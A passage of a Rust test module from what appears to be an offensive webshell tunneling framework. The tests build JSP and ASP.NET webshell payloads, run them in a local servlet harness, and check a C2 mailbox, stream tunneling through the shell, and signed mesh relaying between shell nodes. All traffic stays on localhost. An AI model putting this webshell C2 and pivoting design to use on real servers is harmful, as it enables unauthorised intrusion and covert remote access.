            assert!(payload.contains("MAX_MESSAGE"));
            assert!(payload.contains("X-DSW-Mesh-Node"));
            assert!(payload.contains("MESH_AUTH_FAIL"));
            assert!(payload.contains("MESH_PEER_UNAVAILABLE"));
            if runtime == TunnelRuntime::Jsp {
                assert!(payload.contains("dswMeshForward"));
            } else if runtime == TunnelRuntime::AspNet {
                assert!(payload.contains("DswMeshForward"));
            } else if runtime == TunnelRuntime::Python {
                assert!(payload.contains("mesh_forward"));
            } else if runtime == TunnelRuntime::Node {
                assert!(payload.contains("meshForward"));
            }
        }
        assert!(build_payload(TunnelRuntime::Php, &hash).is_none());
        let jsp = build_payload(TunnelRuntime::Jsp, &hash).unwrap();
        assert!(jsp.contains("SocketChannel") && jsp.contains("ServletOutputStream"));
        let aspx = build_payload(TunnelRuntime::AspNet, &hash).unwrap();
        assert!(aspx.contains("System.Net.Sockets") && aspx.contains("Response.BinaryWrite"));
        assert!(!jsp.contains("<%=") && jsp.ends_with("%>"));
        assert!(aspx.starts_with("<%@ Page"));
    }

    struct JspHarness {
        child: std::process::Child,
        port: u16,
    }

    impl Drop for JspHarness {
        fn drop(&mut self) {
            let _ = self.child.kill();
            let _ = self.child.wait();
        }
    }

    fn jsp_harness_prereqs() -> Option<(std::path::PathBuf, std::path::PathBuf)> {
        let manifest_dir = std::path::Path::new(env!("CARGO_MANIFEST_DIR"));
        let harness = manifest_dir.join("../scripts/jsp-harness/DswJspHarness.java");
        if !harness.is_file() {
            eprintln!("跳过：缺少 scripts/jsp-harness/DswJspHarness.java");
            return None;
        }
        let servlet = [
            "/usr/share/java/servlet-api-4.0.1.jar",
            "/usr/share/java/servlet-api-3.1.jar",
            "/usr/share/java/servlet-api.jar",
        ]
        .iter()
        .map(std::path::PathBuf::from)
        .find(|path| path.is_file())?;
        let java_ok = std::process::Command::new("java")
            .arg("-version")
            .output()
            .map(|output| output.status.success())
            .unwrap_or(false);
        if !java_ok {
            eprintln!("跳过：需要 JDK（java）运行 JSP 夹具");
            return None;
        }
        Some((harness, servlet))
    }

    fn start_jsp_harness(
        harness: &std::path::Path,
        servlet: &std::path::Path,
        jsp_path: &std::path::Path,
        tmpdir: &std::path::Path,
        envs: &[(&str, &str)],
    ) -> JspHarness {
        let port = crate::tunnel::test_util::free_port();
        let mut command = std::process::Command::new("java");
        command
            .arg(format!("-Djava.io.tmpdir={}", tmpdir.display()))
            .arg("-cp")
            .arg(servlet)
            .arg(harness)
            .arg(jsp_path)
            .arg(port.to_string())
            .stdout(std::process::Stdio::null())
            .stderr(std::process::Stdio::null());
        for (key, value) in envs {
            command.env(key, value);
        }
        let child = command.spawn().expect("启动 JSP Servlet 夹具");
        let harness_proc = JspHarness { child, port };
        assert!(
            crate::protocol::wait_http_ready(port, 20_000),
            "JSP Servlet 夹具未在预期时间内就绪"
        );
        harness_proc
    }

    #[test]
    fn jsp_template_executes_c2_mailbox_through_java_harness() {
        let Some((harness, servlet)) = jsp_harness_prereqs() else {
            return;
        };
        let dir =
            std::env::temp_dir().join(format!("dsw-jsp-mailbox-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "jsp-harness-mailbox-token";
        let hash = crate::policy::sha256_hex(token);
        let payload = build_payload(TunnelRuntime::Jsp, &hash).expect("构建 JSP 载荷");
        let jsp_path = dir.join("shell.jsp");
        std::fs::write(&jsp_path, payload).unwrap();
        let tmpdir = dir.join("tmp");
        std::fs::create_dir_all(&tmpdir).unwrap();
        let harness_proc = start_jsp_harness(&harness, &servlet, &jsp_path, &tmpdir, &[]);
        let settings = dosword_sdk::domain::AppSettings::default();
        let client = crate::tunnel::webshell::PhpCarrierClient::new(
            format!("http://127.0.0.1:{}/shell.jsp", harness_proc.port),
            token,
            &settings,
        );
        let ping = client.ping().expect("JSP ping 应成功");
        assert_eq!(ping["runtime"], "jsp");
        assert!(client.c2_mailbox_put(b"").is_err(), "空消息应在客户端拒绝");
        let id = client
            .c2_mailbox_put(&[0u8, 1, 2, 0xff, b'J', b'S', b'P'])
            .expect("JSP 端点投递邮箱");
        assert_eq!(id, 1);
        let batch = client.c2_mailbox_get(0, 10).expect("JSP 端点拉取邮箱");
        assert_eq!(batch.messages.len(), 1);
        assert_eq!(batch.messages[0].data, [0u8, 1, 2, 0xff, b'J', b'S', b'P']);
        assert_eq!(batch.next_id, 1);
        client.c2_mailbox_clear().expect("JSP 端点清空邮箱");
        assert!(
            client
                .c2_mailbox_get(0, 10)
                .expect("JSP 清空后拉取")
                .messages
                .is_empty()
        );
        let id2 = client
            .c2_mailbox_put(b"second")
            .expect("JSP 清空后再次投递");
        assert_eq!(id2, 2, "清空后 id 应单调递增");
        client.destroy();
        drop(harness_proc);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn jsp_template_persistent_state_resumes_stream_across_pull_windows() {
        let Some((harness, servlet)) = jsp_harness_prereqs() else {
            return;
        };
        let dir =
            std::env::temp_dir().join(format!("dsw-jsp-persist-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "jsp-harness-persist-token";
        let hash = crate::policy::sha256_hex(token);
        let payload = build_payload(TunnelRuntime::Jsp, &hash).expect("构建 JSP 载荷");
        let jsp_path = dir.join("shell.jsp");
        std::fs::write(&jsp_path, payload).unwrap();
        let tmpdir = dir.join("tmp");
        std::fs::create_dir_all(&tmpdir).unwrap();
        let harness_proc = start_jsp_harness(&harness, &servlet, &jsp_path, &tmpdir, &[]);

        let listener = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
        let target_addr = listener.local_addr().unwrap().to_string();
        let target = std::thread::spawn(move || {
            use std::io::{Read, Write};
            let (mut sock, _) = listener.accept().unwrap();
            let mut byte = [0u8; 1];
            sock.read_exact(&mut byte).unwrap();
            sock.write_all(b"one").unwrap();
            sock.flush().unwrap();
            sock.read_exact(&mut byte).unwrap();
            sock.write_all(b"two").unwrap();
            sock.flush().unwrap();
        });

        let settings = dosword_sdk::domain::AppSettings::default();
        let client = crate::tunnel::webshell::PhpCarrierClient::new(
            format!("http://127.0.0.1:{}/shell.jsp", harness_proc.port),
            token,
            &settings,
        );
        assert!(
            client.ensure_persistent(),
            "JSP ?op=start 应声明 persistent=true"
        );
        assert!(client.is_persistent());

        let mut engine = crate::tunnel::mux::MuxEngine::new(
            client.wire_id(),
            crate::tunnel::mux::Role::Client,
            crate::tunnel::mux::MuxConfig::default(),
        );
        let sid = engine.open_stream_to(&target_addr).unwrap();
        let open_frames = engine.take_outbound();
        client.push_frames(&open_frames).expect("推送 OPEN 帧");
        let mut saw_open_ok = false;
        client
            .pull_stream(300, |frame| {
                if frame.frame_type == crate::tunnel::frame::FrameType::OpenOk {
                    saw_open_ok = true;
                }
                let _ = engine.ingest(frame);
                true
            })
            .expect("第一 pull 窗口：OPEN_OK");
        assert!(saw_open_ok, "应收到 OPEN_OK");

        let _ = engine.send_data(sid, b"a").expect("发送第一段数据");
        client
            .push_frames(&engine.take_outbound())
            .expect("推送第一段 DATA");
        let mut first_data = Vec::new();
        client
            .pull_stream(400, |frame| {
                if frame.frame_type == crate::tunnel::frame::FrameType::Data {
                    first_data.extend_from_slice(&frame.payload);
                }
                true
            })
            .expect("第二 pull 窗口");
        assert_eq!(first_data, b"one", "第二窗口应收到目标回显");

        let _ = engine.send_data(sid, b"b").expect("发送第二段数据");
        client
            .push_frames(&engine.take_outbound())
            .expect("推送第二段 DATA");
        let mut second_data = Vec::new();
        let mut saw_half_close = false;
        client
            .pull_stream(400, |frame| {
                match frame.frame_type {
                    crate::tunnel::frame::FrameType::Data => {
                        second_data.extend_from_slice(&frame.payload);
                    }
                    crate::tunnel::frame::FrameType::HalfClose => {
                        saw_half_close = true;
                    }
                    _ => {}
                }
                true
            })
            .expect("第三 pull 窗口应恢复同一目标流");
        assert_eq!(
            second_data, b"two",
            "跨 pull 窗口应保持目标流并收到后续数据"
        );
        assert!(saw_half_close, "目标关闭应转发 HALF_CLOSE");

        client.destroy();
        let _ = target.join();
        drop(harness_proc);
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn jsp_template_mesh_relay_forwards_to_owner_via_java_harness() {
        let Some((harness, servlet)) = jsp_harness_prereqs() else {
            return;
        };
        let dir =
            std::env::temp_dir().join(format!("dsw-jsp-mesh-{}", uuid::Uuid::new_v4().simple()));
        std::fs::create_dir_all(&dir).unwrap();
        let token = "jsp-harness-mesh-token";
        let hash = crate::policy::sha256_hex(token);
        let payload = build_payload(TunnelRuntime::Jsp, &hash).expect("构建 JSP 载荷");
        let jsp_path = dir.join("shell.jsp");
        std::fs::write(&jsp_path, payload).unwrap();
        let tmp_a = dir.join("tmp-a");
        let tmp_b = dir.join("tmp-b");
        std::fs::create_dir_all(&tmp_a).unwrap();
        std::fs::create_dir_all(&tmp_b).unwrap();
        let config_path = dir.join("mesh.json");
        let config_str = config_path.to_string_lossy().to_string();
        let harness_a = start_jsp_harness(
            &harness,
            &servlet,
            &jsp_path,
            &tmp_a,
            &[
                ("DSW_MESH_NODE", "a"),
                ("DSW_MESH_CONFIG", config_str.as_str()),
            ],
        );
        let harness_b = start_jsp_harness(
            &harness,
            &servlet,
            &jsp_path,
            &tmp_b,
            &[
                ("DSW_MESH_NODE", "b"),
                ("DSW_MESH_CONFIG", config_str.as_str()),
            ],
        );
        let config = format!(
            "{{\"secret\":\"mesh-jsp-secret\",\"peers\":{{\"a\":\"http://127.0.0.1:{}/shell.jsp\",\"b\":\"http://127.0.0.1:{}/shell.jsp\"}}}}",
            harness_a.port, harness_b.port
        );
        std::fs::write(&config_path, config).unwrap();
        let http = reqwest::blocking::Client::builder()
            .timeout(std::time::Duration::from_secs(10))
            .build()
            .unwrap();

        let put_resp = http
            .post(format!(
                "http://127.0.0.1:{}/shell.jsp?op=c2_put",
                harness_b.port
            ))
            .header("X-DSW-Tunnel-Token", token)
            .header("X-DSW-Mesh-Node", "a")
            .body(b"mesh-jsp-mail".to_vec())
            .send()
            .expect("经非 owner 节点转发投递");
        assert_eq!(put_resp.status().as_u16(), 200);
        let owner_header = put_resp
            .headers()
            .get("x-dsw-mesh-node")
            .and_then(|value| value.to_str().ok())
            .map(str::to_string);
        assert_eq!(owner_header.as_deref(), Some("a"), "响应应回带 owner 节点");
        let put_json: serde_json::Value =
            serde_json::from_str(&put_resp.text().expect("读取投递响应")).expect("解析投递响应");
        assert_eq!(put_json["ok"], true);
        assert_eq!(put_json["id"], 1);

        let get_resp = http
            .get(format!(
                "http://127.0.0.1:{}/shell.jsp?op=c2_get&after=0&limit=10",
                harness_a.port
            ))
            .header("X-DSW-Tunnel-Token", token)
            .send()
            .expect("在 owner 节点拉取邮箱");
        assert_eq!(get_resp.status().as_u16(), 200);
        let get_json: serde_json::Value =
            serde_json::from_str(&get_resp.text().expect("读取拉取响应")).expect("解析拉取响应");
        let data_b64 = get_json["messages"][0]["data"]
            .as_str()
            .expect("邮箱消息 data");
        use base64::Engine as _;
        let data = base64::engine::general_purpose::STANDARD
            .decode(data_b64)
            .unwrap();
        assert_eq!(data, b"mesh-jsp-mail");

        let bad_sig = http
            .get(format!(
                "http://127.0.0.1:{}/shell.jsp?op=ping",
                harness_a.port
            ))
            .header("X-DSW-Tunnel-Token", token)
            .header("X-DSW-Mesh-From", "b")
            .header("X-DSW-Mesh-Ts", "1")
            .header("X-DSW-Mesh-Sig", "deadbeef")
            .send()
            .expect("发送伪造签名请求");
        assert_eq!(bad_sig.status().as_u16(), 403);
        assert_eq!(bad_sig.text().unwrap(), "MESH_AUTH_FAIL");

        let unavailable = http
            .get(format!(
                "http://127.0.0.1:{}/shell.jsp?op=ping",
                harness_b.port
            ))
            .header("X-DSW-Tunnel-Token", token)
            .header("X-DSW-Mesh-Node", "missing")
            .send()
            .expect("发送未知 owner 请求");
        assert_eq!(unavailable.status().as_u16(), 502);
        assert_eq!(unavailable.text().unwrap(), "MESH_PEER_UNAVAILABLE");

        drop(harness_b);
        drop(harness_a);
        let _ = std::fs::remove_dir_all(&dir);
    }
}
